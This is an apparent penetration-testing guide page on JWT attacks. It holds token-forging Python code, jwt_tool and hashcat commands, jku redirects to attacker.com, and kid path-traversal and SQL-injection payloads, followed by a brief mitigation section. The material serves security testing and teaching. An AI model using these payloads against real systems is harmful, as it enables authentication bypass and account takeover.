# JWT Attacks

> **OWASP Mapping:** WSTG-ATHN-01 — Testing for Credentials Transported over an Encrypted Channel
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-345
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

JSON Web Tokens (JWTs) are the dominant session and authentication token format in modern web applications, APIs, and microservice architectures. Their stateless nature -- carrying all authentication data within the token itself -- is both their advantage and their vulnerability. When signature verification is absent, misconfigured, or bypassable, an attacker can forge tokens granting arbitrary access.

Detection risk is low because JWT attacks target cryptographic and validation logic rather than generating anomalous traffic patterns. A forged token is structurally identical to a legitimate one, and applications process it through the same code path. Only applications with token integrity monitoring or centralized validation logging can detect these attacks.

---

## Technical Deep-Dive

### JWT Structure

A JWT consists of three Base64URL-encoded segments separated by periods:

```
header.payload.signature

eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiIxMjM0IiwibmFtZSI6IkpvaG4iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3MDkwMDAwMDB9.
[signature bytes]
```

**Header** (algorithm and type):
```json
{"alg": "RS256", "typ": "JWT"}
```

**Payload** (claims):
```json
{
  "sub": "1234",
  "name": "John",
  "role": "user",
  "iat": 1709000000,
  "exp": 1709086400
}
```

**Common Claims:**
- `sub` -- Subject (user ID)
- `iss` -- Issuer
- `aud` -- Audience
- `exp` -- Expiration time
- `iat` -- Issued at
- `nbf` -- Not before
- `jti` -- JWT ID (unique identifier)
- Custom claims: `role`, `scope`, `email`, `tenant_id`

### None Algorithm Attack

The most fundamental JWT vulnerability -- setting the algorithm to "none" removes signature verification entirely.

**Attack:**

```python
import base64, json

# Original token header: {"alg": "RS256", "typ": "JWT"}
# Modify to: {"alg": "none", "typ": "JWT"}

header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({
    "sub": "1234",
    "name": "John",
    "role": "admin",  # Escalated from "user"
    "exp": 9999999999
}).encode()).rstrip(b'=')

# Token with empty signature
forged_token = header.decode() + '.' + payload.decode() + '.'
```

**Variations to test:**
```
"alg": "none"
"alg": "None"
"alg": "NONE"
"alg": "nOnE"
```

Also try with and without the trailing period (empty signature segment).

**jwt_tool Command:**

```bash
# Automated none algorithm attack
python3 jwt_tool.py <token> -X a

# Manual none algorithm with claim tampering
python3 jwt_tool.py <token> -X a -T -pc role -pv admin
```

### Algorithm Confusion (RS256 to HS256)

When an application uses RS256 (asymmetric -- signs with private key, verifies with public key), switching to HS256 (symmetric -- signs and verifies with same key) can be devastating. If the library uses the public key for verification regardless of algorithm, and the attacker knows the public key, they can sign a token with HS256 using the public key as the HMAC secret.

**Attack Flow:**

```
1. Obtain the application's RSA public key:
   - /jwks.json, /.well-known/jwks.json
   - /oauth/discovery/keys
   - SSL/TLS certificate public key
   - Open source code repositories

2. Forge token:
   Header: {"alg": "HS256", "typ": "JWT"}
   Payload: {"sub": "1234", "role": "admin"}
   Signature: HMAC-SHA256(header.payload, RSA_PUBLIC_KEY)

3. Submit the forged token
4. Server reads alg=HS256, uses its "verification key" (the public key) as HMAC secret
5. Verification succeeds because attacker signed with the same key
```

**jwt_tool Command:**

```bash
# Algorithm confusion with public key
python3 jwt_tool.py <token> -X k -pk public_key.pem
```

**Important:** This attack depends on the server using a single key variable for both RSA and HMAC verification. Modern libraries are generally patched against this, but legacy implementations remain vulnerable.

### JWK Header Injection

The JWK (JSON Web Key) header parameter allows embedding the verification key directly in the token. If the server trusts this embedded key:

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "n": "[attacker's public key modulus]",
    "e": "AQAB"
  }
}
```

**Attack:**

```bash
# Generate attacker key pair
openssl genrsa -out attacker.pem 2048
openssl rsa -in attacker.pem -pubout -out attacker_pub.pem

# Sign token with attacker's private key
# Embed attacker's public key in JWK header
# Server verifies using embedded JWK -- verification succeeds
```

**jwt_tool Command:**

```bash
# JWK header injection
python3 jwt_tool.py <token> -X i
```

### JKU and x5u Header Manipulation

`jku` (JWK Set URL) and `x5u` (X.509 Certificate URL) headers point to a remote endpoint containing the verification key. Redirecting these to an attacker-controlled server provides the verification key:

```json
{
  "alg": "RS256",
  "jku": "https://attacker.com/.well-known/jwks.json"
}
```

**Attack:**

1. Generate an RSA key pair
2. Host a JWKS endpoint on attacker's server containing the public key
3. Sign the JWT with the attacker's private key
4. Set `jku` to point to the attacker's JWKS endpoint
5. Server fetches the attacker's JWKS, retrieves the public key, verifies the signature

**Bypass URL Validation:**

```
jku=https://attacker.com/.well-known/jwks.json                    # Direct
jku=https://target.com/.well-known/jwks.json@attacker.com         # URL confusion
jku=https://target.com/redirect?url=https://attacker.com/jwks     # Open redirect
jku=https://attacker.com#target.com/.well-known/jwks.json         # Fragment
jku=https://target.com%00.attacker.com/jwks.json                  # Null byte
```

### Kid Parameter Injection

The `kid` (Key ID) parameter identifies which key to use for verification. If this value is used in file system operations, database queries, or command execution without sanitization:

**Path Traversal via kid:**

```json
{
  "alg": "HS256",
  "kid": "../../../dev/null"
}
```

If the server reads the key file specified by `kid`, `/dev/null` returns an empty string. Sign the token with an empty string as the HMAC secret.

```json
{
  "alg": "HS256",
  "kid": "../../../proc/sys/kernel/hostname"
}
```

If the content of the file is known or predictable, use it as the HMAC key.

**SQL Injection via kid:**

```json
{
  "alg": "HS256",
  "kid": "key1' UNION SELECT 'attacker_controlled_secret' -- "
}
```

If kid is used in a SQL query to retrieve the signing key, SQL injection can force the server to use an attacker-controlled secret.

**jwt_tool Commands:**

```bash
# kid path traversal to /dev/null
python3 jwt_tool.py <token> -X k -pk /dev/null

# kid SQL injection
python3 jwt_tool.py <token> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
```

### Claim Tampering

If signature verification is bypassed or absent, modifying payload claims provides direct impact:

```json
// Original claims
{"sub": "user123", "role": "user", "email": "user@target.com"}

// Tampered claims
{"sub": "admin", "role": "admin", "email": "admin@target.com"}
```

**High-value claims to modify:**
- `sub` -- Change to admin user ID
- `role` / `roles` -- Escalate to admin, superadmin
- `scope` -- Add write, admin, or wildcard scopes
- `email` -- Change to target user's email
- `tenant_id` -- Access different tenant's data
- `exp` -- Extend expiration to far future
- `iss` -- Change issuer to test validation

**jwt_tool Claim Tampering:**

```bash
# Tamper role claim
python3 jwt_tool.py <token> -T -pc role -pv admin

# Tamper multiple claims
python3 jwt_tool.py <token> -T -pc sub -pv "admin" -pc role -pv "superadmin"
```

### JWT Secret Brute Force

For HMAC-signed tokens (HS256/HS384/HS512), weak secrets can be cracked:

```bash
# hashcat - mode 16500 for JWT
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# jwt_tool brute force
python3 jwt_tool.py <token> -C -d /usr/share/wordlists/rockyou.txt

# jwt-cracker (Node.js)
jwt-cracker -t <token> -a alphanumeric -l 6
```

**Common weak secrets:**
```
secret, password, 123456, changeme, [application name]
HS256-secret, jwt-secret, signing-key, api-key
```

Once the secret is known, forge arbitrary tokens with valid signatures.

### Nested JWT Attacks

Some implementations use nested JWTs (JWE wrapping JWS). Attack surface:

- Decrypt the outer JWE layer (if encryption key is weak or leaked)
- Apply standard JWS attacks to the inner token
- Test if the application accepts an unwrapped (non-encrypted) JWS when it expects nested JWT
- Check if encryption and signing use the same key

### Burp Suite JWT Testing Workflow

**JWT Editor Extension:**

1. Install JWT Editor from BApp Store
2. Captured JWTs are automatically highlighted in Proxy history
3. In Repeater, the JWT tab displays decoded header and payload
4. Modify claims directly in the editor
5. Use the "Attack" dropdown for:
   - None algorithm
   - Embedded JWK
   - Key confusion
6. Sign with attacker-generated keys from the JWT Editor Keys tab

**Workflow:**

```
1. Capture authenticated request with JWT in Proxy
2. Send to Repeater
3. Switch to JWT tab in request editor
4. Decode and analyze header claims (alg, kid, jku, jwk)
5. Test none algorithm: change alg to "none", clear signature
6. Test claim tampering: modify role/sub, re-sign if possible
7. Test algorithm confusion: if RS256, try HS256 with public key
8. Check response for success indicators
```

---

## Detection & Mitigation Awareness

Defenders monitor for:
- Tokens with `alg: none` in access logs
- Algorithm mismatches between expected and received tokens
- Tokens with embedded JWK or unusual jku/x5u values
- Token claims that do not match the authenticated user
- Tokens with abnormally long expiration times

**Well-implemented defenses that block these attacks:**
- Whitelist allowed algorithms (reject `none`, enforce specific algorithm)
- Hardcode the verification key rather than deriving from token headers
- Validate `iss`, `aud`, and `exp` claims server-side
- Use asymmetric algorithms (RS256, ES256) over symmetric (HS256)
- Implement token revocation via jti blacklist or short expiration + refresh tokens

---

## Cross-References

- [OAuth/OIDC Attacks](oauth-oidc-attacks.md) -- JWT as OAuth access token and OIDC ID token
- [Session Management](session-management.md) -- JWT-based session management
- [Token Predictability](../11-cryptography-and-tokens/token-predictability.md) -- Token entropy analysis
- [SSO Attacks](sso-attacks.md) -- JWT in SSO implementations

---

## References

- OWASP Testing Guide: WSTG-ATHN-01
- RFC 7519: JSON Web Token (JWT)
- RFC 7515: JSON Web Signature (JWS)
- PortSwigger Web Security Academy: JWT Attacks
- Auth0: Critical Vulnerabilities in JSON Web Token Libraries
- jwt_tool Documentation: https://github.com/ticarpi/jwt_tool
- hashcat Wiki: JWT Cracking (mode 16500)
- NVD: CVE-2015-9235 (Algorithm None Attack)
- NVD: CVE-2016-10555 (Algorithm Confusion)
